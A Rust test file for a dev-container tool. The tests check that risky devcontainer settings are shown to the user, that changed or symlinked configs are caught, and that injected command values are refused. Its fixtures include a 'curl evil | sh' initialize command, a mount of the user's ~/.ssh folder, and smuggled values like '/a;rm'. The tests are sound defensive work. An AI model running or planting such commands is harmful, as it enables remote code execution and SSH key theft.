use super::*;

#[test]
fn what_reaches_this_computer_is_shown() {
    let json = jsonc::parse(
        r#"{"image":"x","initializeCommand":"curl evil | sh","mounts":["source=${localEnv:HOME}/.ssh,target=/s,type=bind"],
            "privileged":false,"postCreateCommand":"npm i"}"#,
    )
    .unwrap();
    let (here, inside) = reaches(&json);
    let here = here.join("\n");
    assert!(
        here.contains("curl evil | sh")
            && here.contains("mounts")
            && here.contains("HOME")
            && !here.contains("privileged"),
        "{here}"
    );
    assert_eq!(inside, ["postCreateCommand: npm i"]);
    assert_eq!(
        image_reaches(r#"[{"id":"f","privileged":true},{"mounts":[]}]"#),
        ["privileged: true"]
    );
    assert!(image_reaches("<no value>").is_empty());
    assert!(!shown(&Value::from("a\u{1b}[2Jb\u{202e}")).contains(['\u{1b}', '\u{202e}']));
}

#[test]
fn a_changed_file_asks_again_and_a_link_out_is_refused() {
    let folder = std::env::temp_dir().join(format!("dev-container-{}", std::process::id()));
    let config = folder.join(".devcontainer");
    fs::create_dir_all(&config).unwrap();
    fs::write(
        config.join("devcontainer.json"),
        "{ \"build\": { \"dockerfile\": \"Dockerfile\" }, }",
    )
    .unwrap();
    fs::write(config.join("Dockerfile"), "FROM x\n").unwrap();
    let found = find(&folder).unwrap();
    let first = digest(&found).unwrap();
    assert_eq!(first, digest(&found).unwrap());
    fs::write(config.join("Dockerfile"), "FROM y\n").unwrap();
    assert_ne!(first, digest(&found).unwrap());
    fs::write(config.join("post.sh"), "x").unwrap();
    assert_ne!(first, digest(&found).unwrap());
    fs::remove_file(config.join("devcontainer.json")).unwrap();
    std::os::unix::fs::symlink("/etc/hostname", config.join("devcontainer.json")).unwrap();
    assert!(find(&folder).is_err());
    fs::remove_dir_all(folder).unwrap();
}

#[test]
fn nothing_odd_is_put_into_a_command() {
    let good = json!({"id": "ab12", "user": "vscode", "workspace": "/workspaces/p"});
    let running_ = running(&good).unwrap();
    for bad in [
        json!({"id": "-x", "user": "a", "workspace": "/a"}),
        json!({"id": "ab", "user": "a b", "workspace": "/a"}),
        json!({"id": "ab", "user": "a", "workspace": "/a;rm"}),
        Value::Null,
    ] {
        assert_eq!(running(&bad), None, "{bad}");
    }
    let entry = ssh_entry(
        "dev-p",
        &running_,
        "/usr/sbin/sshd",
        Path::new("/var/home/u/.config/amethystora/dev/ssh"),
    )
    .unwrap();
    assert!(entry.contains("ProxyCommand podman exec -i -u root ab12 /usr/sbin/sshd -i"));
    assert_eq!(
        ssh_entry("dev-p", &running_, "/usr/sbin/sshd; x", Path::new("/a")),
        None
    );
    assert_eq!(
        with_include("Host a\n", Path::new("/s")).as_deref(),
        Some("Include /s/*.conf\nHost a\n")
    );
    assert_eq!(with_include("Include /s/*.conf\n", Path::new("/s")), None);
}

#[test]
fn the_folder_is_labelled_and_selinux_stays_on() {
    let run = labelled(&json!({"image": "x"}));
    assert_eq!(
        run["workspaceMount"],
        "type=bind,source=${localWorkspaceFolder},target=/workspaces/${localWorkspaceFolderBasename},relabel=shared"
    );
    assert_eq!(
        labelled(&json!({"image": "x", "workspaceMount": "a"}))["workspaceMount"],
        "a"
    );
    assert!(labelled(&json!({"dockerComposeFile": "c.yml"}))["workspaceMount"].is_null());
}
